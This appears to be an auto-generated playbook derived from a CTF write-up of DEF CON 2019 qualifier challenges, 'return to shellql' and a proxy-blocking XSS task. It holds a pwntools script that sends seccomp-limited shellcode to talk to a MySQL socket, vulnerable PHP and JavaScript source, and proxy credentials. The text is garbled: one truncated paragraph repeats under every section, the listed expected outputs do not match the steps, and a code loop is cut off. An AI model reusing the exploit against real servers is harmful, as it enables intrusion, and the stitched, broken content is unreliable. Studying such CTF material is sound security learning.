# DEF CON CTF Qualifier 2019

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F2710AAD5171FB67`
> Repository: balsn/ctf_writeup
> Original path: 20190513-defconctfqual/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20190513-defconctfqual/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** 20190513 Defconctfqual
**Difficulty:** 

## Description

This is the most disappointing and astonishing challenge in this year's DEFCON qual. We have the source code of the server: The shellme() is implemented as a php extension. We also have the binary shellme.so. Basically it will execute shellcode with seccomp protection. The description of the challenge mentions the flag is in /flag, so we probably need local file inclusion or RCE to read the flag. Because seccomp is enabled when executing the shellcode, we can only read/write the file descriptors that are already opened: 0. stdin 1. stdout 2. stderr 3. /tmp/.ZendSem.jTNX5u: it's opend as RW, which seems to be a php temp file. 4. MySQL socket The only fd that could be used to read loca files w

## Concept

This is the most disappointing and astonishing challenge in this year's DEFCON qual. We have the source code of the server: The shellme() is implemented as a php extension. We also have the binary shellme.so. Basically it will execute shellcode with seccomp protection. The description of the challenge mentions the flag is in /flag, so we probably need local file inclusion or RCE to read the flag. Because seccomp is enabled when executing the shellcode, we can only read/write the file descriptors that are already opened: 0. stdin 1. stdout 2. stderr 3. /tmp/.ZendSem.jTNX5u: it's opend as RW, which seems to be a php temp file. 4. MySQL socket The only fd that could be used to read loca files w

## Objective

Reproduce the documented solution for DEF CON CTF Qualifier 2019 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- return_to_shellql
- return_to_shellql (command 2)
- return_to_shellql (command 3)
- Solution 1: XSS

## Tools

python, pwntools, file

## Phases

### exploitation: return_to_shellql

This is the most disappointing and astonishing challenge in this year's DEFCON qual. We have the source code of the server: The shellme() is implemented as a php extension. We also have the binary shellme.so. Basically it will execute shellcode with seccomp protection. The description of the challenge mentions the flag is in /flag, so we probably need local file inclusion or RCE to read the flag. Because seccomp is enabled when executing the shellcode, we can only read/write the file descriptors

```php
#!/usr/bin/php-cgi
<?php

if (isset($_GET['source']))
{
   show_source(__FILE__);
   exit();
}

$link = mysqli_connect('127.0.0.1:31337', 'shellql', 'shellql', 'shellql');

//sleep(300);

if (isset($_POST['shell']))
{
   $hexdshell = bin2hex($_POST['shell']);
   $txt = "HERE is shell length = " . (strlen($hexdshell)/2) . "-----------------------------\n" . $hexdshell . "\n------------------------------\n";
   $myfile = file_put_contents('/tmp/logs.txt', $txt.PHP_EOL , FILE_APPEND | LOCK_EX);
   fwrite($myfile, $txt);
   fclose($myfile);

   if (strlen($_POST['shell']) <= 1000)
   {
          echo $_POST['shell'];
          shellme($_POST['shell']);
   }
   exit();
}
```

**Expected:** ATTENTION: SeoulPlusBadAss, please PM me ASAP or you will just be unhappy later

### exploitation: return_to_shellql (command 2)

This is the most disappointing and astonishing challenge in this year's DEFCON qual. We have the source code of the server: The shellme() is implemented as a php extension. We also have the binary shellme.so. Basically it will execute shellcode with seccomp protection. The description of the challenge mentions the flag is in /flag, so we probably need local file inclusion or RCE to read the flag. Because seccomp is enabled when executing the shellcode, we can only read/write the file descriptors

```python
#!/usr/bin/env python2

from pwn import *
import requests
import sys
import string

context(arch='amd64', os='linux')
query = '\x03' + sys.argv[1] if sys.argv[1] else raw_input('> ')
packet = p32(len(query)) + query
stdout = 1
sql_fd = 4
payload  = shellcraft.echo('\n', stdout) # for 200 response
payload += shellcraft.pushstr (packet)
payload += shellcraft.write(sql_fd, 'rsp', len(packet))
payload += shellcraft.read(sql_fd, 'rsp', 10000)
payload += shellcraft.write(stdout, 'rsp', 'rax')
shellcode = asm(payload)
url = "http://shellretql.quals2019.oooverflow.io:9090/cgi-bin/index.php" 
r = requests.post(url, data={'shell': shellcode})

print repr(r.text)
print
printable = set(string.printable) - set('\x0c\x0b')
print ''.join([i if i in printable else ' ' for i in r.text])
```

**Expected:** ATTENTION: SeoulPlusBadAss, please PM me ASAP or you will just be unhappy later

### exploitation: return_to_shellql (command 3)

This is the most disappointing and astonishing challenge in this year's DEFCON qual. We have the source code of the server: The shellme() is implemented as a php extension. We also have the binary shellme.so. Basically it will execute shellcode with seccomp protection. The description of the challenge mentions the flag is in /flag, so we probably need local file inclusion or RCE to read the flag. Because seccomp is enabled when executing the shellcode, we can only read/write the file descriptors

```php
$myfile = file_put_contents('/tmp/logs.txt', $txt.PHP_EOL , FILE_APPEND | LOCK_EX);
  fwrite($myfile, $txt);
  fclose($myfile);
```

**Expected:** ATTENTION: SeoulPlusBadAss, please PM me ASAP or you will just be unhappy later

### exploitation: Solution 1: XSS

In this challenge, we're given a proxy PAC file_file). It's used to automatically determine the request should be proxied or not. We launch Chromium with this proxy server and try to visit oooverflow.io: The proxy returns a webpage saying "http://oooverflow.io is blocked." We can also submit a link to admin to send a site unblock request. After a few trial and error, we observe: 1. If the url contains oooverflow (excluding the GET parameter), the page will be blocked. 2. On the block page, there

```javascript
function FindProxyForURL(url, host) {
 /* The only overflow employees can access is Order of the Overflow. Log in with OnlyOne:Overflow */
 if (shExpMatch(host, 'oooverflow.io')) return 'DIRECT';return 'PROXY ooops.quals2019.oooverflow.io:8080';
}
```

**Expected:** returns a webpage saying "http://oooverflow.

### exploitation: Solution 1: XSS (command 2)

In this challenge, we're given a proxy PAC file_file). It's used to automatically determine the request should be proxied or not. We launch Chromium with this proxy server and try to visit oooverflow.io: The proxy returns a webpage saying "http://oooverflow.io is blocked." We can also submit a link to admin to send a site unblock request. After a few trial and error, we observe: 1. If the url contains oooverflow (excluding the GET parameter), the page will be blocked. 2. On the block page, there

```bash
# Chromium will ask for the credentials. Log in with OnlyOne:Overflow as documented in the PAC file.
chromium --proxy-server="ooops.quals2019.oooverflow.io:8080" "http://oooverflow.io"
```

**Expected:** returns a webpage saying "http://oooverflow.

### exploitation: Solution 1: XSS (command 3)

In this challenge, we're given a proxy PAC file_file). It's used to automatically determine the request should be proxied or not. We launch Chromium with this proxy server and try to visit oooverflow.io: The proxy returns a webpage saying "http://oooverflow.io is blocked." We can also submit a link to admin to send a site unblock request. After a few trial and error, we observe: 1. If the url contains oooverflow (excluding the GET parameter), the page will be blocked. 2. On the block page, there

```javascript
function split_url(u) {
    u = decodeURIComponent(u); // Stringify
    output = u[0];
    for (i=1;i";
    }
    console.log(output)
    return output
}
window.onload = function () {
    d = document.getElementById("blocked");
    d.innerHTML=(split_url(document.location) + " is blocked")
}
```

**Expected:** returns a webpage saying "http://oooverflow.

## Failed Approaches / Negative Results

- PhantomsJS local file inclusion: @vtim found PhantomJS has to visit file:/// protocol such that the local file will be the same origin, but in this challenge it's visiting http:// protocol. We cannot read local files by this approach.
- DNS rebinding: Actually this should not be considered as failed attempts. We use DNS rebinding technique to read the content of http://{target_ip}:5000/ and http://{target_ip}:5000/admin/view/19. Unfortunately we didn't notice the HTML comment.

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20190513-defconctfqual/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20190513-defconctfqual/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
